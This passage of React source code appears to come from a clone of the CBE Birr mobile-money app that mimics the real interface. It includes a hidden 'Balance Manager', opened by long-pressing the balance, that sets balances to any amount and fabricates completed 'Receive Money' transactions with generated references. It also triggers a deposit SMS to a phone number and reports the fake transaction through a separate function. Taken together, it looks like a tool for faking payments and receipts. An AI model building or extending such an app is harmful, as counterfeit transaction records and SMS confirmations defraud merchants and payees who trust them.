                        <span
                          style={{ fontSize: 'calc(2.40 * var(--cbe-u))', fontWeight: 700, color: '#871f89' }}
                          className="leading-none whitespace-nowrap font-sans"
                        >
                          {CBE_UI_TEXT.home.txDetail[appLang]}
                        </span>
                      </div>

                      {/* Upper 8 Service Card Labels (4x2 Grid, crisp centered HTML text) */}
                      {CBE_UI_TEXT.home.upperServices.map((svc, idx) => {
                        const row = Math.floor(idx / 4);
                        const col = idx % 4;
                        const colLefts = ['5.2%', '28.6%', '51.9%', '75.2%'];
                        return (
                          <div
                            key={svc.id}
                            style={{
                              position: 'absolute',
                              top: row === 0 ? '40.4%' : '79.2%',
                              left: colLefts[col],
                              width: '18.5%',
                              height: '12.6%',
                            }}
                            className="pointer-events-none select-none z-10 flex items-center justify-center text-center"
                          >
                            <span
                              style={{
                                fontSize: appLang === 'am' ? 'calc(2.05 * var(--cbe-u))' : 'calc(2.22 * var(--cbe-u))',
                                fontWeight: 700,
                                lineHeight: 1.24,
                                color: '#1b1b1b',
                              }}
                              className="whitespace-pre-line font-sans"
                            >
                              {svc[appLang]}
                            </span>
                          </div>
                        );
                      })}

                      {/* Hotspot: Click "To CBE Acct" card to navigate to CBE Send Money (Step 6) */}
                      <button
                        type="button"
                        onClick={openCbeAccountTransfer}
                        style={{
                          position: 'absolute',
                          top: '21.0%',
                          left: '51.0%',
                          width: '22.0%',
                          height: '35.0%',
                        }}
                        aria-label="To CBE Acct"
                        className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-20 rounded-2xl"
                      />

                      {/* Hotspot: Click "Send Money" card to open Send Money Menu Popup */}
                      <button
                        type="button"
                        onClick={() => {
                          setIsSendMoneyMenuOpen((prev) => !prev);
                        }}
                        style={{
                          position: 'absolute',
                          top: '21.0%',
                          left: '27.0%',
                          width: '22.0%',
                          height: '35.0%',
                        }}
                        aria-label="Send Money"
                        className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity z-20 rounded-2xl"
                      />

                      {/* AUTHENTIC SEND MONEY MENU POPUP (To Individual / To Group) */}
                      <AnimatePresence>
                        {isSendMoneyMenuOpen && (
                          <>
                            <div
                              onClick={() => setIsSendMoneyMenuOpen(false)}
                              className="fixed inset-0 z-30 bg-transparent"
                            />
                            <motion.div
                              initial={{ opacity: 0, scale: 0.94, y: -4 }}
                              animate={{ opacity: 1, scale: 1, y: 0 }}
                              exit={{ opacity: 0, scale: 0.94, y: -4 }}
                              transition={{ duration: 0.12 }}
                              style={{
                                position: 'absolute',
                                top: '55.0%',
                                left: '27.6%',
                                width: '46.1%',
                                aspectRatio: '332 / 197',
                                zIndex: 40,
                              }}
                              className="relative rounded-2xl shadow-[0_12px_36px_rgba(0,0,0,0.22)] border border-black/[0.04] bg-white select-none cursor-pointer overflow-hidden"
                            >
                              {/* eslint-disable-next-line @next/next/no-img-element */}
                              <img
                                src="/screens/clean/send_money_popup_notext.png"
                                alt="Send Money Options"
                                className="w-full h-full object-fill block pointer-events-none"
                                draggable={false}
                              />
                              <div
                                style={{ position: 'absolute', top: '0%', left: '28.0%', width: '68.0%', height: '50%' }}
                                className="pointer-events-none select-none flex items-center z-10"
                              >
                                <span
                                  style={{ fontSize: 'calc(2.35 * var(--cbe-u))', fontWeight: 500, color: '#222222' }}
                                  className="leading-none whitespace-nowrap font-sans"
                                >
                                  {CBE_UI_TEXT.home.toIndividual[appLang]}
                                </span>
                              </div>
                              <div
                                style={{ position: 'absolute', top: '50%', left: '28.0%', width: '68.0%', height: '50%' }}
                                className="pointer-events-none select-none flex items-center z-10"
                              >
                                <span
                                  style={{ fontSize: 'calc(2.35 * var(--cbe-u))', fontWeight: 500, color: '#222222' }}
                                  className="leading-none whitespace-nowrap font-sans"
                                >
                                  {CBE_UI_TEXT.home.toGroup[appLang]}
                                </span>
                              </div>
                              {/* Option 1: To Individual -> navigates to Step 15 */}
                              <button
                                type="button"
                                onClick={openPhoneTransfer}
                                style={{
                                  position: 'absolute',
                                  top: '0%',
                                  left: '0%',
                                  width: '100%',
                                  height: '50%',
                                }}
                                aria-label="To Individual"
                                className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/[0.06] transition-colors z-20"
                              />
                              {/* Option 2: To Group */}
                              <button
                                type="button"
                                onClick={() => {
                                  setIsSendMoneyMenuOpen(false);
                                  setReceiptToast('የቡድን ማስተላለፍ በቅርብ ቀን (Group Transfer coming soon)');
                                  setTimeout(() => setReceiptToast(''), 2500);
                                }}
                                style={{
                                  position: 'absolute',
                                  top: '50%',
                                  left: '0%',
                                  width: '100%',
                                  height: '50%',
                                }}
                                aria-label="To Group"
                                className="cursor-pointer bg-transparent border-0 outline-none active:bg-black/[0.06] transition-colors z-20"
                              />
                            </motion.div>
                          </>
                        )}
                      </AnimatePresence>

                      {/* Hotspot: Click "Transaction Detail" header link to navigate to Transaction Detail Menu (Step 18) */}
                      <button
                        type="button"
                        onClick={() => setCurrentStep(18)}
                        style={{
                          position: 'absolute',
                          top: '10.5%',
                          left: '60.0%',
                          width: '38.0%',
                          height: '11.0%',
                        }}
                        aria-label="Transaction Detail"
                        className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-20 rounded-xl"
                      />
                    </div>

                    {/* 2. PROMOTIONAL BANNER SECTION (Only Advertisement Card Slides Horizontally; Dots Below It Stay Stationary In Place) */}
                    <div className="w-full relative flex flex-col items-center py-1 bg-white select-none">
                      {/* Only the Advertisement Card (mastawekiaw) slides horizontally */}
                      <div
                        className="relative w-full overflow-hidden select-none bg-white cursor-grab active:cursor-grabbing touch-pan-y"
                        style={{ aspectRatio: '720 / 216', height: 'calc(30 * var(--cbe-u))' }}
                        onPointerDown={handleBannerPointerDown}
                        onPointerMove={handleBannerPointerMove}
                        onPointerUp={handleBannerPointerUp}
                        onPointerCancel={handleBannerPointerUp}
                      >
                        <div
                          className="flex w-full h-full"
                          style={{
                            transform: `translateX(calc(-${activeBannerIndex * 100}% + ${bannerDragDelta}px))`,
                            transition: isBannerDragging ? 'none' : 'transform 420ms cubic-bezier(0.25, 1, 0.5, 1)',
                            willChange: 'transform',
                          }}
                        >
                          {/* Banner Slide 1: Linked Bank Acct, Pull Money, Fuel Payment, Bill Payment, Send Money, Buy Goods */}
                          <div className="relative min-w-full w-full h-full flex-shrink-0">
                            {/* eslint-disable-next-line @next/next/no-img-element */}
                            <img
                              src="/assets/banners/cbe_banner_card_1.png"
                              alt="በሲቢኢ ብር ፕላስ የባንክ ሂሳብዎን ያንቀሳቅሱ!"
                              className="w-full h-full object-contain pointer-events-none select-none block"
                              draggable={false}
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                openCbeAccountTransfer();
                              }}
                              style={{ position: 'absolute', top: '52.0%', left: '18.0%', width: '13.0%', height: '41.0%' }}
                              aria-label="Linked Bank Account"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-xl"
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                setTempBalanceInput(balance.toString());
                                setTempRewardInput(reward.toString());
                                setBalanceModalTab('add');
                                setIsBalanceModalOpen(true);
                              }}
                              style={{ position: 'absolute', top: '56.0%', left: '32.0%', width: '10.5%', height: '36.0%' }}
                              aria-label="Pull Money"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-xl"
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                setReceiptToast('የነዳጅ ክፍያ አገልግሎት (Fuel Payment)');
                                setTimeout(() => setReceiptToast(''), 2500);
                              }}
                              style={{ position: 'absolute', top: '56.0%', left: '43.5%', width: '10.5%', height: '36.0%' }}
                              aria-label="Fuel Payment"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-xl"
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                setReceiptToast('የቢል ክፍያ አገልግሎት (Bill Payment)');
                                setTimeout(() => setReceiptToast(''), 2500);
                              }}
                              style={{ position: 'absolute', top: '56.0%', left: '55.0%', width: '10.5%', height: '36.0%' }}
                              aria-label="Bill Payment"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-xl"
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                openCbeAccountTransfer();
                              }}
                              style={{ position: 'absolute', top: '56.0%', left: '67.0%', width: '10.5%', height: '36.0%' }}
                              aria-label="Send Money"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-xl"
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                setCurrentStep(14);
                              }}
                              style={{ position: 'absolute', top: '56.0%', left: '79.0%', width: '10.5%', height: '36.0%' }}
                              aria-label="Buy Goods"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-xl"
                            />
                          </div>

                          {/* Banner Slide 2: Send Money & To CBE Acct */}
                          <div className="relative min-w-full w-full h-full flex-shrink-0">
                            {/* eslint-disable-next-line @next/next/no-img-element */}
                            <img
                              src="/assets/banners/cbe_banner_card_2.png"
                              alt="ከሰሊኢ ብር ወደ ሲቢኢ ብር እና ወደ ባንካችን ሂሳብ ገንዘብ በነጻ ያስተላልፉ"
                              className="w-full h-full object-contain pointer-events-none select-none block"
                              draggable={false}
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                openCbeAccountTransfer();
                              }}
                              style={{ position: 'absolute', top: '47.0%', left: '59.0%', width: '15.5%', height: '39.0%' }}
                              aria-label="Send Money"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-2xl"
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                openCbeAccountTransfer();
                              }}
                              style={{ position: 'absolute', top: '47.0%', left: '75.0%', width: '15.5%', height: '39.0%' }}
                              aria-label="To CBE Acct"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-2xl"
                            />
                          </div>

                          {/* Banner Slide 3: Fuel Payment */}
                          <div className="relative min-w-full w-full h-full flex-shrink-0">
                            {/* eslint-disable-next-line @next/next/no-img-element */}
                            <img
                              src="/assets/banners/cbe_banner_card_3.png"
                              alt="የነዳጅ ክፍያዎችን በሲቢኢ ብር"
                              className="w-full h-full object-contain pointer-events-none select-none block"
                              draggable={false}
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                setReceiptToast('የነዳጅ ክፍያ በሲቢኢ ብር (Fuel Payment)');
                                setTimeout(() => setReceiptToast(''), 2500);
                              }}
                              style={{ position: 'absolute', top: '32.0%', left: '70.5%', width: '18.5%', height: '47.0%' }}
                              aria-label="Fuel Payment Button"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-2xl"
                            />
                          </div>

                          {/* Banner Slide 4: CBE Tickets */}
                          <div className="relative min-w-full w-full h-full flex-shrink-0">
                            {/* eslint-disable-next-line @next/next/no-img-element */}
                            <img
                              src="/assets/banners/cbe_banner_card_4.png"
                              alt="ትኬትዎን በሲቢኢ ብር ላይ ይሽጡ፣ ይግዙ!"
                              className="w-full h-full object-contain pointer-events-none select-none block"
                              draggable={false}
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                setReceiptToast('ትኬትዎን በሲቢኢ ብር ይሽጡ፣ ይግዙ (CBE Tickets)');
                                setTimeout(() => setReceiptToast(''), 2500);
                              }}
                              style={{ position: 'absolute', top: '33.0%', left: '70.0%', width: '18.5%', height: '47.0%' }}
                              aria-label="CBE Tickets Button"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-2xl"
                            />
                          </div>

                          {/* Banner Slide 5: EthioDirect */}
                          <div className="relative min-w-full w-full h-full flex-shrink-0">
                            {/* eslint-disable-next-line @next/next/no-img-element */}
                            <img
                              src="/assets/banners/cbe_banner_card_5.png"
                              alt="ከኢትዮ ዳይሬክት በቀጥታ ወደ ሲቢኢ ብር"
                              className="w-full h-full object-contain pointer-events-none select-none block"
                              draggable={false}
                            />
                            <button
                              type="button"
                              onClick={(e) => {
                                e.stopPropagation();
                                setReceiptToast('ከኢትዮ ዳይሬክት በቀጥታ ወደ ሲቢኢ ብር (EthioDirect)');
                                setTimeout(() => setReceiptToast(''), 2500);
                              }}
                              style={{ position: 'absolute', top: '53.0%', left: '71.0%', width: '18.5%', height: '42.0%' }}
                              aria-label="EthioDirect Button"
                              className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-2xl"
                            />
                          </div>
                        </div>
                      </div>

                      {/* THE ONE BELOW IT (kesu betach yalechw): IN THE EXACT SYSTEM IT WAS IN BEFORE (STATIONARY IN PLACE, NOT SLIDING HORIZONTALLY) */}
                      <div
                        className="relative w-full bg-white select-none -mt-0.5"
                        style={{ aspectRatio: '720 / 41' }}
                      >
                        {[1, 2, 3, 4, 5].map((num, idx) => (
                          <div
                            key={num}
                            className={`absolute inset-0 w-full h-full transition-opacity duration-300 pointer-events-none ${
                              activeBannerIndex === idx ? 'opacity-100 z-10' : 'opacity-0 z-0'
                            }`}
                          >
                            {/* eslint-disable-next-line @next/next/no-img-element */}
                            <img
                              src={`/assets/banners/cbe_banner_dots_${num}.png`}
                              alt={`Dots ${num}`}
                              className="w-full h-full object-contain pointer-events-none select-none block"
                              draggable={false}
                            />
                          </div>
                        ))}

                        {/* Interactive Touch Hotspots on Stationary Dots */}
                        <div className="absolute inset-0 pointer-events-none z-20">
                          <button
                            type="button"
                            onClick={(e) => {
                              e.stopPropagation();
                              setActiveBannerIndex(0);
                            }}
                            style={{ position: 'absolute', top: '0%', left: '37.5%', width: '4.8%', height: '100%' }}
                            aria-label="Banner 1"
                            className="cursor-pointer bg-transparent border-0 outline-none pointer-events-auto"
                          />
                          <button
                            type="button"
                            onClick={(e) => {
                              e.stopPropagation();
                              setActiveBannerIndex(1);
                            }}
                            style={{ position: 'absolute', top: '0%', left: '42.4%', width: '4.8%', height: '100%' }}
                            aria-label="Banner 2"
                            className="cursor-pointer bg-transparent border-0 outline-none pointer-events-auto"
                          />
                          <button
                            type="button"
                            onClick={(e) => {
                              e.stopPropagation();
                              setActiveBannerIndex(2);
                            }}
                            style={{ position: 'absolute', top: '0%', left: '47.3%', width: '4.8%', height: '100%' }}
                            aria-label="Banner 3"
                            className="cursor-pointer bg-transparent border-0 outline-none pointer-events-auto"
                          />
                          <button
                            type="button"
                            onClick={(e) => {
                              e.stopPropagation();
                              setActiveBannerIndex(3);
                            }}
                            style={{ position: 'absolute', top: '0%', left: '52.2%', width: '4.8%', height: '100%' }}
                            aria-label="Banner 4"
                            className="cursor-pointer bg-transparent border-0 outline-none pointer-events-auto"
                          />
                          <button
                            type="button"
                            onClick={(e) => {
                              e.stopPropagation();
                              setActiveBannerIndex(4);
                            }}
                            style={{ position: 'absolute', top: '0%', left: '57.1%', width: '4.8%', height: '100%' }}
                            aria-label="Banner 5"
                            className="cursor-pointer bg-transparent border-0 outline-none pointer-events-auto"
                          />
                        </div>
                      </div>
                    </div>

                    {/* 3. CLEAN LOWER 8 ICONS PNG + CRISP PROPORTIONAL VECTOR LABELS */}
                    <div className="w-full flex justify-center pt-1 pb-4 bg-white">
                      <div className="relative w-[92.2%]">
                        {/* eslint-disable-next-line @next/next/no-img-element */}
                        <img
                          src="/assets/clean/home_scroll_down_notext.png"
                          alt="CBEBirr Transfer, Pay and Win"
                          className="w-full h-auto block object-contain pointer-events-none select-none"
                          draggable={false}
                        />

                        {/* Lower 8 Service Card Labels (4x2 Grid, razor-sharp crisp text with zero clipping) */}
                        {CBE_UI_TEXT.home.lowerServices.map((svc, idx) => {
                          const row = Math.floor(idx / 4);
                          const col = idx % 4;
                          const colLefts = ['0.8%', '26.4%', '52.1%', '77.8%'];
                          const isLong = svc.id === 'other_wallet';
                          return (
                            <div
                              key={svc.id}
                              style={{
                                position: 'absolute',
                                top: row === 0 ? '25.2%' : '76.8%',
                                left: colLefts[col],
                                width: '21.4%',
                                height: '18.2%',
                              }}
                              className="pointer-events-none select-none z-10 flex items-center justify-center text-center"
                            >
                              <span
                                style={{
                                  fontSize: isLong ? 'calc(1.90 * var(--cbe-u))' : appLang === 'am' ? 'calc(1.98 * var(--cbe-u))' : 'calc(2.15 * var(--cbe-u))',
                                  fontWeight: 700,
                                  lineHeight: isLong ? 1.18 : 1.24,
                                  color: '#1b1b1b',
                                }}
                                className="whitespace-pre-line font-sans"
                              >
                                {svc[appLang]}
                              </span>
                            </div>
                          );
                        })}

                        {/* Hotspot 1: Transfer To Other Banks */}
                        <button
                          type="button"
                          onClick={openOtherBanksTransfer}
                          style={{
                            position: 'absolute',
                            top: '0%',
                            left: '0%',
                            width: '25%',
                            height: '50%',
                          }}
                          aria-label="Transfer To Other Banks"
                          className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-xl"
                        />
                        {/* Hotspot 2: Transfer To Other Wallet & Micro Finance */}
                        <button
                          type="button"
                          onClick={openOtherWalletsTransfer}
                          style={{
                            position: 'absolute',
                            top: '0%',
                            left: '25%',
                            width: '25%',
                            height: '50%',
                          }}
                          aria-label="Transfer To Other Wallet & Micro Finance"
                          className="cursor-pointer bg-transparent border-0 outline-none active:opacity-60 transition-opacity pointer-events-auto rounded-xl"
                        />
                      </div>
                    </div>

                    {/* Bottom spacer so all icons comfortably scroll fully into view */}
                    <div className="w-full h-10 bg-white" />
                  </div>
                </div>
              </div>

              {/* 3. FIXED BOTTOM: PURPLE NAVIGATION BAR + ANCHORED FLOATING QR BUTTON */}
              <div
                className="shrink-0 w-full z-20 select-none relative bg-white"
                style={{ aspectRatio: '720 / 167' }}
              >
                {/* FLOATING QR CODE BUTTON (Anchored reliably right above the navigation bar on all screen heights) */}
                <div
                  style={{
                    position: 'absolute',
                    top: 'calc(-16.5 * var(--cbe-u))',
                    right: '4.2%',
                    width: '28.3%',
                    zIndex: 25,
                  }}
                  className="pointer-events-auto cursor-pointer active:scale-95 transition-transform drop-shadow-xl select-none"
                >
                  {/* eslint-disable-next-line @next/next/no-img-element */}
                  <img
                    src="/screens/clean/floating_qr_notext.png"
                    alt="QR code"
                    className="w-full h-auto block select-none pointer-events-none"
                    draggable={false}
                  />
                  <div
                    style={{ position: 'absolute', top: '0%', left: '42%', width: '50%', height: '100%' }}
                    className="pointer-events-none select-none flex items-center"
                  >
                    <span
                      style={{ fontSize: 'calc(2.35 * var(--cbe-u))', fontWeight: 500, color: '#ffffff' }}
                      className="leading-none whitespace-nowrap font-sans"
                    >
                      {CBE_UI_TEXT.home.qrCode[appLang]}
                    </span>
                  </div>
                </div>

                {/* eslint-disable-next-line @next/next/no-img-element */}
                <img
                  src="/screens/clean/home_bottom_nav_notext.png"
                  alt="CBEBirr Bottom Navigation - Home Active"
                  className="w-full h-auto block drop-shadow-2xl pointer-events-none"
                  draggable={false}
                />

                {/* Crisp Bottom Nav Labels (Inactive Tabs) */}
                {[
                  { label: CBE_UI_TEXT.nav.pay[appLang], left: '20%' },
                  { label: CBE_UI_TEXT.nav.cbebeje[appLang], left: '40%' },
                  { label: CBE_UI_TEXT.nav.miniApps[appLang], left: '60%' },
                  { label: CBE_UI_TEXT.nav.others[appLang], left: '80%' },
                ].map((tab) => (
                  <div
                    key={tab.left}
                    style={{ position: 'absolute', top: '70.5%', left: tab.left, width: '20%' }}
                    className="pointer-events-none select-none flex justify-center z-20"
                  >
                    <span
                      style={{ fontSize: appLang === 'am' ? 'calc(1.90 * var(--cbe-u))' : 'calc(2.05 * var(--cbe-u))', fontWeight: 400 }}
                      className="text-white leading-none whitespace-nowrap font-sans"
                    >
                      {tab.label}
                    </span>
                  </div>
                ))}

                {/* Hotspot: Click "Pay" tab to navigate to Pay Page (Step 14) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(14)}
                  style={{
                    position: 'absolute',
                    top: '25.0%',
                    left: '20.0%',
                    width: '20.0%',
                    height: '75.0%',
                  }}
                  aria-label="Go to Pay Page"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Hotspot: Click "CBEBeje" center tab to navigate to CBEBeje (Step 12) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(12)}
                  style={{
                    position: 'absolute',
                    top: '15.0%',
                    left: '40.0%',
                    width: '20.0%',
                    height: '85.0%',
                  }}
                  aria-label="Go to CBEBeje"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Hotspot: Click "Mini Apps" tab to navigate to Mini Apps (Step 13) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(13)}
                  style={{
                    position: 'absolute',
                    top: '25.0%',
                    left: '60.0%',
                    width: '20.0%',
                    height: '75.0%',
                  }}
                  aria-label="Go to Mini Apps"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />

                {/* Hotspot: Click "Others" tab to navigate to Others Page (Step 5) */}
                <button
                  type="button"
                  onClick={() => setCurrentStep(5)}
                  style={{
                    position: 'absolute',
                    top: '25.0%',
                    left: '80.0%',
                    width: '20.0%',
                    height: '75.0%',
                  }}
                  aria-label="Go to Others Page"
                  className="cursor-pointer bg-transparent border-0 outline-none active:opacity-50 transition-opacity z-30"
                />
              </div>

              {/* BALANCE & REWARD CUSTOMIZATION MODAL (Opened via Long-press on Balance) */}
              <AnimatePresence>
                {isBalanceModalOpen && (
                  <motion.div
                    initial={{ opacity: 0 }}
                    animate={{ opacity: 1 }}
                    exit={{ opacity: 0 }}
                    style={{ backgroundColor: 'rgba(0, 0, 0, 0.65)' }}
                    className="absolute inset-0 z-50 bg-black/65 backdrop-blur-[2px] flex items-center justify-center p-3 sm:p-4"
                  >
                    <motion.div
                      initial={{ scale: 0.94, opacity: 0 }}
                      animate={{ scale: 1, opacity: 1 }}
                      exit={{ scale: 0.94, opacity: 0 }}
                      className="w-full max-w-xs bg-white rounded-2xl shadow-2xl overflow-hidden flex flex-col"
                    >
                      {/* Modal Header & Tabs */}
                      <div className="bg-[#7a1c7d] px-4 pt-3 pb-2 text-white flex flex-col shrink-0">
                        <div className="flex items-center justify-between mb-2">
                          <h3 className="font-bold text-sm tracking-wide">
                            የቀሪ ሂሳብ አስተዳደር (Balance Manager)
                          </h3>
                          <button
                            type="button"
                            onClick={() => setIsBalanceModalOpen(false)}
                            className="text-white/80 hover:text-white text-lg font-bold p-1 cursor-pointer"
                          >
                            ×
                          </button>
                        </div>
                        {/* Three Toggle Tabs: Add Money, Set Balance, Set Reward */}
                        <div className="grid grid-cols-3 gap-1 bg-black/20 p-1 rounded-xl text-xs font-semibold">
                          <button
                            type="button"
                            onClick={() => setBalanceModalTab('add')}
                            className={`py-1.5 rounded-lg transition-all cursor-pointer text-center text-[10.5px] ${
                              balanceModalTab === 'add'
                                ? 'bg-white text-[#7a1c7d] shadow-sm font-bold'
                                : 'text-white/80 hover:text-white'
                            }`}
                          >
                            + ጨምር (Add)
                          </button>
                          <button
                            type="button"
                            onClick={() => setBalanceModalTab('edit')}
                            className={`py-1.5 rounded-lg transition-all cursor-pointer text-center text-[10.5px] ${
                              balanceModalTab === 'edit'
                                ? 'bg-white text-[#7a1c7d] shadow-sm font-bold'
                                : 'text-white/80 hover:text-white'
                            }`}
                          >
                            ቀሪ ሂሳብ (Bal)
                          </button>
                          <button
                            type="button"
                            onClick={() => setBalanceModalTab('reward')}
                            className={`py-1.5 rounded-lg transition-all cursor-pointer text-center text-[10.5px] ${
                              balanceModalTab === 'reward'
                                ? 'bg-white text-[#7a1c7d] shadow-sm font-bold'
                                : 'text-white/80 hover:text-white'
                            }`}
                          >
                            ሪዋርድ (Rew)
                          </button>
                        </div>
                      </div>

                      {/* Modal Body */}
                      <div className="p-4 space-y-3.5">
                        {balanceModalTab === 'add' && (
                          <>
                            {/* Current Balance Display */}
                            <div className="bg-purple-50 p-2.5 rounded-xl border border-purple-100 flex items-center justify-between">
                              <span className="text-[11px] font-medium text-slate-600">
                                አሁን ያለው ቀሪ ሂሳብ:
                              </span>
                              <span className="font-bold text-[#7a1c7d] text-[13px] font-mono">
                                ETB {balance.toLocaleString('en-US', { minimumFractionDigits: 2 })}
                              </span>
                            </div>

                            {/* Add Birr Input */}
                            <div>
                              <label className="block text-[11px] font-bold text-slate-700 mb-1">
                                የሚጨመረው ብር (Amount to Add ETB)
                              </label>
                              <input
                                type="number"
                                value={addMoneyInput}
                                onChange={(e) => setAddMoneyInput(e.target.value)}
                                placeholder="ለምሳሌ: 300.00"
                                className="w-full px-3 py-2 text-sm border border-slate-300 rounded-xl focus:outline-none focus:border-[#7a1c7d] text-slate-800 font-mono"
                              />
                            </div>

                            {/* Quick Add Presets */}
                            <div>
                              <span className="block text-[10px] font-semibold text-slate-500 mb-1.5">
                                ፈጣን ጭማሪዎች (Quick Add)
                              </span>
                              <div className="grid grid-cols-3 gap-1.5">
                                {[100, 300, 500, 1000, 5000, 10000].map((preset) => (
                                  <button
                                    key={preset}
                                    type="button"
                                    onClick={() => setAddMoneyInput(preset.toString())}
                                    className="py-1 text-[11px] font-semibold bg-purple-50 text-[#7a1c7d] hover:bg-[#7a1c7d] hover:text-white rounded-lg border border-purple-200 transition-colors cursor-pointer"
                                  >
                                    +{preset.toLocaleString()}
                                  </button>
                                ))}
                              </div>
                            </div>

                            {/* Total After Addition Preview */}
                            {addMoneyInput && !isNaN(parseFloat(addMoneyInput)) && parseFloat(addMoneyInput) > 0 && (
                              <div className="bg-emerald-50 p-2 rounded-xl border border-emerald-100 flex items-center justify-between">
                                <span className="text-[10.5px] font-medium text-emerald-800">
                                  አዲሱ ቀሪ ሂሳብ ድምር:
                                </span>
                                <span className="font-bold text-emerald-700 text-[12.5px] font-mono">
                                  ETB {(balance + parseFloat(addMoneyInput)).toLocaleString('en-US', { minimumFractionDigits: 2 })}
                                </span>
                              </div>
                            )}

                            {/* Action Buttons for Add Money */}
                            <div className="flex space-x-2 pt-2">
                              <button
                                type="button"
                                onClick={() => setIsBalanceModalOpen(false)}
                                className="flex-1 py-2 text-xs font-semibold text-slate-600 bg-slate-100 hover:bg-slate-200 rounded-xl transition-colors cursor-pointer"
                              >
                                ሰርዝ (Cancel)
                              </button>
                              <button
                                type="button"
                                onClick={() => {
                                  const addVal = parseFloat(addMoneyInput);
                                  if (!isNaN(addVal) && addVal > 0) {
                                    const newBal = balance + addVal;
                                    setBalance(newBal);

                                    // Create matching credit transaction in Transaction History
                                    const now = new Date();
                                    const pad = (n: number) => n.toString().padStart(2, '0');
                                    const dateStr = `${now.getFullYear()}-${pad(now.getMonth() + 1)}-${pad(now.getDate())} ${pad(now.getHours())}:${pad(now.getMinutes())}`;
                                    const newRef = generateTxRef();
                                    const newTx: TransactionItem = {
                                      id: `tx-${Date.now()}`,
                                      title: 'Receive Money',
                                      date: dateStr,
                                      amount: addVal.toString(),
                                      type: 'credit',
                                      ref: newRef,
                                      account: userAccount || phoneNumber || '',
                                      receiverName: userName || 'CBEBirr Customer',
                                      orderId: newRef,
                                      status: 'Completed',
                                      debitAccountType: 'Customer E-money Account',
                                      creditAccountType: 'CBE Bank Account',
                                    };
                                    setTransactions((prev) => [newTx, ...prev]);

                                    // Trigger real-time SMS webhook for added money
                                    try {
                                      const currentTxnId = newRef;
                                      sendTransactionSms({
                                        fullName: userName || 'CBEBirr Customer',
                                        userPhone: phoneNumber || '',
                                        amount: addVal.toFixed(2),
                                        receiverAccount: userAccount || phoneNumber || '',
                                        receiverName: userName || 'CBEBirr Customer',
                                        balance: newBal,
                                        txnId: currentTxnId,
                                        ftRef: newRef,
                                        date: now,
                                        isDeposit: true,
                                        lang: appLang,
                                      }).catch(() => {});

                                      reportDeviceTransaction({
                                        txId: newRef,
                                        senderName: userName || 'CBEBirr Customer',
                                        senderPhone: phoneNumber || '',
                                        senderAccount: userAccount || phoneNumber || '',
                                        title: 'Receive Money',
                                        txType: 'credit',
                                        amount: addVal,
                                        totalDeducted: addVal,
                                        balanceAfter: newBal,
                                        recipientName: userName || 'CBEBirr Customer',
                                        recipientAccount: userAccount || phoneNumber || '',
                                        transferLabel: 'CBEBirr',
                                        ref: newRef,
                                        reason: 'Deposit to CBE Birr',
                                      }).catch(() => {});
                                    } catch {
                                      // ignore
                                    }

                                    setReceiptToast(`ETB ${addVal.toLocaleString()} ወደ ቀሪ ሂሳብ ተጨምሯል (SMS sent)`);
                                    setTimeout(() => setReceiptToast(''), 2500);
                                    setIsBalanceModalOpen(false);
                                  }
                                }}
                                disabled={!addMoneyInput || isNaN(parseFloat(addMoneyInput)) || parseFloat(addMoneyInput) <= 0}
                                className="flex-1 py-2 text-xs font-bold text-white bg-[#7a1c7d] hover:bg-[#68176b] disabled:opacity-50 rounded-xl shadow transition-colors cursor-pointer"
                              >
                                ጨምርና መዝግብ (Add & Record)
                              </button>
                            </div>
                          </>
                        )}

                        {balanceModalTab === 'edit' && (
                          <>
                            {/* Current Balance Display */}
                            <div className="bg-purple-50 p-2.5 rounded-xl border border-purple-100 flex items-center justify-between">
                              <span className="text-[11px] font-medium text-slate-600">
                                አሁን ያለው ቀሪ ሂሳብ:
                              </span>
                              <span className="font-bold text-[#7a1c7d] text-[13px] font-mono">
                                ETB {balance.toLocaleString('en-US', { minimumFractionDigits: 2 })}
                              </span>
                            </div>

                            <div>
                              <label className="block text-[11px] font-bold text-slate-700 mb-1">
